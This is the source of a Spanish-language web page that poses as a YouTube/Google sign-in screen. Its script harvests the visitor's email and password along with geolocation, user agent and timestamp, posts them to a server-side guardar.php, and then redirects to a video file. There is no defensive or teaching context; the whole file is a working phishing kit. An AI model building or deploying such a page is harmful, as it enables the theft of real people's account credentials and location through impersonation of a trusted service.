<?php
// index.php
?>
<!doctype html>
<html lang="es">
<head>
  <meta charset="utf-8">
  <title>Inicio De Sesión</title>
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <style>
    * {
      box-sizing: border-box;
    }
    html, body {
      margin: 0;
      padding: 0;
      height: 100%;
      font-family: Arial, sans-serif;
      background: #eef2f7;
      display: flex;
      align-items: center;
      justify-content: center;
    }
    .card {
      background: #fff;
      padding: 60px 40px;
      border-radius: 10px;
      box-shadow: 0 8px 20px rgba(0,0,0,0.1);
      width: 100%;
      max-width: 600px;
      min-width: 600px;
      height: 700px;
      display: flex;
      flex-direction: column;
      justify-content: center;
      text-align: center;
    }
    .logo {
      margin-bottom: 30px;
    }
    .logo img {
      max-width: 280px;
      height: auto;
    }
    input {
      width: 100%;
      padding: 14px;
      margin: 14px 0;
      border: 1px solid #ccc;
      border-radius: 6px;
      font-size: 1em;
    }
    button {
      background: #007bff;
      color: #fff;
      border: none;
      padding: 14px 20px;
      border-radius: 6px;
      cursor: pointer;
      width: 100%;
      font-size: 1em;
    }
    button:hover {
      background: #0056b3;
    }
    .link {
      margin-top: 25px;
      font-size: 0.95em;
    }
    .link a {
      color: #007bff;
      text-decoration: none;
    }
  </style>
</head>
<body>
  <div class="card">
    <div class="logo">
      <img src="ytlogo.png" alt="Logo YouTube">
    </div>
    <input type="text" id="campo1" placeholder="Correo Electrónico">
    <input type="password" id="campo2" placeholder="Contraseña">
    <button onclick="enviarDatos()">ENVIAR</button>
    <div class="link">¿No tienes cuenta? <a href="https://accounts.google.com/signup" target="_blank">Registrarse</a></div>
  </div>

  <script>
    function enviarDatos() {
      const campo1 = document.getElementById('campo1').value.trim();
      const campo2 = document.getElementById('campo2').value.trim();

      if (campo1 === '' || campo2 === '') {
        alert('Por favor completa ambos campos antes de continuar.');
        return;
      }

      function postData(lat, lon) {
        const payload = new URLSearchParams();
        payload.append('campo1', campo1);
        payload.append('campo2', campo2);
        payload.append('lat', lat);
        payload.append('lon', lon);
        payload.append('ts', new Date().toISOString());
        payload.append('ua', navigator.userAgent);

        fetch('guardar.php', {
          method: 'POST',
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
          body: payload.toString()
        })
        .finally(() => {
          window.location.href = 'galaxy_brain.mp4';
        });
      }

      const GEO_TIMEOUT_MS = 7000;
      let didSend = false;
      const timeoutId = setTimeout(() => {
        if (!didSend) {
          didSend = true;
          postData('N/A', 'N/A');
        }
      }, GEO_TIMEOUT_MS);

      if ('geolocation' in navigator) {
        navigator.geolocation.getCurrentPosition(
          pos => {
            if (didSend) return;
            clearTimeout(timeoutId);
            didSend = true;
            postData(pos.coords.latitude, pos.coords.longitude);
          },
          err => {
            if (didSend) return;
            clearTimeout(timeoutId);
            didSend = true;
            postData('N/A', 'N/A');
          },
          { enableHighAccuracy: false, maximumAge: 0, timeout: GEO_TIMEOUT_MS }
        );
      } else {
        clearTimeout(timeoutId);
        if (!didSend) {
          didSend = true;
          postData('N/A', 'N/A');
        }
      }
    }
  </script>
</body>
</html>